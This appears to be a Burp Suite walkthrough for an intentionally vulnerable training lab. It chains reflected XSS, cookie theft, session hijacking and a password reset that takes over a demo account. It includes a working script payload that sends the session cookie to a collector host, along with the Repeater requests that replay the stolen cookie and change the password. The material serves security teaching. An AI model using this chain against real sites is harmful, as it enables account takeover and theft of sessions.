# Harborline Operations Hub — Burp Suite Walkthrough

**Reflected XSS → Cookie Theft → Session Hijacking → Account Takeover → Password Reset**

This walkthrough uses **Burp Suite** (Community or Professional) for almost everything. After starting the lab, you only need a browser (Burp's embedded browser is ideal) and Burp's **Proxy**, **Repeater**, and **Decoder** tabs. No `curl`, `grep`, or log parsing required.

> [!CAUTION]
> **Training environment only.** This lab is intentionally vulnerable and, while running, is publicly reachable through Cloudflare Quick Tunnels. Anyone with the tunnel URL can access it. Use only fictional demo accounts or throwaway accounts you create yourself, never enter real credentials or data, and run `./lab.sh clean` as soon as you are finished.

---

## Before you begin

You need:

- Docker Engine with Compose v2 running
- Bash
- Burp Suite (Community Edition is enough)
- Burp's embedded browser (Proxy → Intercept → **Open browser**), or any browser configured to proxy through Burp

Start the lab from the repository root:

```bash
./lab.sh up
```

The script prints two URLs. Note them down:

| URL | What it is |
| --- | --- |
| `TARGET` | The Harborline handbook (`https://<words>.trycloudflare.com`) |
| `COLLECTOR` | The request collector that captures stolen cookies (`https://<words>.trycloudflare.com`) |

You can reprint them later with `./lab.sh url` and `cat .loot_url`.

**Demo account (the victim):**

```text
Email:    maya.chen@harborline.example
Password: Harborline!2026
```

The same credentials are on the sign-in page. You can also create a fresh account at `/register` if you want to practice against a classmate's account.

**Burp setup:** Open Burp, go to **Proxy → Intercept** and make sure interception is **off** (so traffic flows normally into HTTP history). Open Burp's browser and use it for the rest of the walkthrough. HTTPS through the tunnel hosts works out of the box because Burp's browser trusts Burp's CA certificate.

> **Why one browser?** For the lab, having the "victim" browser go through Burp makes the cookie-theft request visible in **Proxy → HTTP history**. In a real attack, the attacker would read that request from their own collector server instead. If you later use a separate victim browser/device, the collector logs (`./lab.sh logs`) still show the captured cookie.

---

## Step 1 — Sign in as the victim and inspect the cookie

In Burp's browser, open:

```text
TARGET/login
```

Sign in as Maya with the demo credentials above. You land on the handbook, signed in as **Maya Chen · Operations Lead**.

Now look at **Proxy → HTTP history** in Burp:

1. Find the `POST /login` request.
2. Select it and look at the **Response** pane.
3. Find the `Set-Cookie` header:

```text
Set-Cookie: harborline_session=eyJfcGVybWFuZW50Ijp0cnVlLC...; Secure; Path=/; SameSite=None
```

Notice there is **no `HttpOnly`** attribute. That is the first flaw: page JavaScript can read the session cookie with `document.cookie`.

*Optional:* In the browser console, type `document.cookie` and press Enter — the same `harborline_session=...` value appears.

---

## Step 2 — Confirm the reflected XSS in Repeater

In **Proxy → HTTP history**, find any `GET /search?...` request to `TARGET` and right-click → **Send to Repeater**.

In the Repeater tab, change the request target to include the URL-encoded test payload:

```text
GET /search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E HTTP/1.1
```

(%3C is `<`, %3E is `>`, %2F is `/`.) Press **Send**. If you prefer, you can paste the raw `<script>alert(1)</script>` into the request line, select it, and use Burp's **Ctrl-U** URL-encode shortcut instead.

Look at the **Response** pane. Inside the results heading you will see the raw, unencoded markup:

```html
<script>alert(1)</script>
```

The angle brackets were not converted to `&lt;` and `&gt;`. Open the same URL in Burp's browser and an alert pops up. The real payload in Step 4 is silent.

*Why it works:* `app/templates/search.html` renders the search term with `{{ q | safe }}`, so the browser treats it as HTML/JavaScript instead of text.

---

## Step 3 — Build the weaponized link with Decoder

The payload reads the victim's cookie and sends it to the collector as an image request (no CORS setup needed):

```text
<script>new Image().src='COLLECTOR/steal?c='+encodeURIComponent(document.cookie)</script>
```

Replace `COLLECTOR` with the collector URL from `./lab.sh up` (keep the `/steal` path).

Now encode it:

1. Open Burp's **Decoder** tab.
2. Paste the full payload (with your real `COLLECTOR` URL substituted).
3. Choose **Encode as → URL**.
4. Copy the encoded output.

Build the final link by appending it to the handbook search URL:

```text
TARGET/search?q=<PASTE URL-ENCODED PAYLOAD HERE>
```

Keep this link handy for the next step.

---

## Step 4 — Deliver the payload and capture the cookie in Burp

Paste the full link into the address bar of the **same Burp browser window where Maya is signed in** and press Enter.

What you see on the page:

- The handbook loads normally.
- The results heading reads `Results for` followed by blank space (the script tag has no visible text).
- No popup appears — the payload runs silently in the background.

Now open **Proxy → HTTP history** in Burp and find the new request to the **collector** host:

```text
GET /steal?c=harborline_session%3DeyJfcGVybWFuZW50Ijp0cnVl... HTTP/1.1
Host: <collector>
```

That request is the stolen cookie leaving the victim's browser. To read it:

1. Copy the value after `c=` from the request line.
2. Paste it into **Decoder**, choose **Decode as → URL**.

You get the full cookie:

```text
harborline_session=eyJfcGVybWFuZW50Ijp0cnVlLCJ1c2VyX2lkIjoxLCJzZXNzaW9uX3ZlcnNpb24iOjF9...
```

Copy this `harborline_session=...` string. That is the stolen credential.

> **Using a separate victim browser or another student's laptop?** The `/steal` request will go to the lab's collector instead of your Burp history. Read it from the collector logs with `./lab.sh logs` (or `docker compose logs --no-color loot`) and copy the `harborline_session=...` value from there. Everything else in Burp works the same.

---

## Step 5 — Hijack the session in Repeater

The attacker does not need Maya's password or her browser. The stolen cookie is the entire credential.

In **Proxy → HTTP history**, find a `GET /search` request to `TARGET` (any one works) and right-click → **Send to Repeater**. Then:

1. Change the request target to `GET /profile`.
2. Find the `Cookie:` header. If one is already present from the browser session, **delete it**.
3. Add your own header line:

```text
Cookie: harborline_session=<PASTE STOLEN COOKIE VALUE HERE>
```

4. Press **Send**.

The response is **HTTP 200** and contains Maya's profile: `Maya Chen`, `Operations Lead`, `maya.chen@harborline.example`.

Try removing the `Cookie:` header and sending again: you get **302** with `Location: .../login?next=/profile`. The stolen cookie is what grants access.

---

## Step 6 — Reset Maya's password using only the stolen session

Keep the same Repeater tab (or duplicate it) and turn the request into the password-reset request:

**Method and target:**

```text
POST /reset-password HTTP/1.1
```

**Headers:**

```text
Host: <handbook host>
Cookie: harborline_session=<STOLEN COOKIE VALUE>
Content-Type: application/json
Accept: application/json
```

**Body:**

```json
{"new_password":"Harborline-Reset-2027!"}
```

In Repeater, switch the method to `POST`, add the `Content-Type` and `Accept` headers, and paste the JSON body at the bottom. If Burp doesn't update the length automatically, right-click inside the message and choose **Update Content-Length** (or enable automatic Content-Length updates in Repeater settings).

Press **Send**. Expected response:

```text
HTTP/2 200
content-type: application/json
set-cookie: harborline_session=; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Max-Age=0; Secure; Path=/; SameSite=None

{"ok":true,"message":"Password updated. Sign in again with your new password."}
```

The password changed with **no current password, no CSRF token, no email confirmation, no MFA, and no re-authentication** — only the stolen session cookie.

The response clears the current session because the handler ends all sessions after a password change (it increments `session_version`). The attacker signs in again with the new password in the next step.

*Optional check:* Remove the `Cookie:` header and resend the same request. You get **401** with:

```json
{"ok":false,"error":"Your session has ended. Sign in again to update your password."}
```

---

## Step 7 — Confirm the takeover and the lockout

Maya's password is now `Harborline-Reset-2027!`.

In Burp's browser:

1. Open `TARGET/profile` — you are redirected to the sign-in page because Maya's original session was revoked.
2. Try `Harborline!2026` — rejected with "We couldn't sign you in with those details."
3. Sign in with `Harborline-Reset-2027!` — you land on the handbook and **My profile** works again.

Or confirm in Repeater: send `POST /login` with `Content-Type: application/x-www-form-urlencoded` and body:

```text
email=maya.chen%40harborline.example&password=Harborline-Reset-2027%21
```

You get **302** to `/search` and a fresh `Set-Cookie: harborline_session=...`. Use that new cookie on `GET /profile` and you are still Maya.

Maya is locked out until she learns the new password. The attacker has full access to her account.

---

## Step 8 — Reset the lab

```bash
# Stop containers and close both public tunnels; keep the DB volume for inspection
./lab.sh down

# Or full reset: containers, volume, logs, generated files, downloaded cloudflared
./lab.sh clean
```

- `./lab.sh down` keeps the database, so the changed password persists into the next `up`.
- `./lab.sh clean` deletes the database volume; the next `./lab.sh up` recreates Maya with `Harborline!2026`.

Tear the lab down as soon as your session ends.

---

## Quick troubleshooting

| Problem | Fix |
| --- | --- |
| No traffic in Burp HTTP history | Use Burp's embedded browser (**Proxy → Intercept → Open browser**), and make sure the browser's proxy points at Burp (default `127.0.0.1:8080`). |
| `/steal` request is missing after Step 4 | You opened the link in a different browser/profile that isn't signed in or isn't proxied through Burp. Use the same signed-in Burp browser, or read the cookie from `./lab.sh logs`. |
| Script doesn't run from the link | Make sure the payload is fully URL-encoded (use Burp Decoder) and you copied the entire link. Verify the raw payload first in Step 2. |
| `document.cookie` is empty in the console | You are not signed in on that exact origin. Sign in at `TARGET/login`, not a different hostname or localhost. |
| Reset returns `401` | The `Cookie:` header is missing, the cookie is stale, or it was already invalidated by an earlier password reset. Run `./lab.sh clean && ./lab.sh up` and repeat. |
| Reset returns `400` | New password is fewer than 8 characters, over 128 characters, or in a form post the confirmation doesn't match. |
| `Set-Cookie` still shows old password/state | `./lab.sh down` keeps the volume. Use `./lab.sh clean` to reset demo accounts and passwords. |
| Tunnel URL no longer works | Quick Tunnels are ephemeral. Run `./lab.sh url`; if it fails, restart with `./lab.sh down && ./lab.sh up` and update `TARGET`/`COLLECTOR`. |

For architecture, the vulnerability explanation, the original curl-based reference walkthrough, and more troubleshooting, see [README.md](README.md).
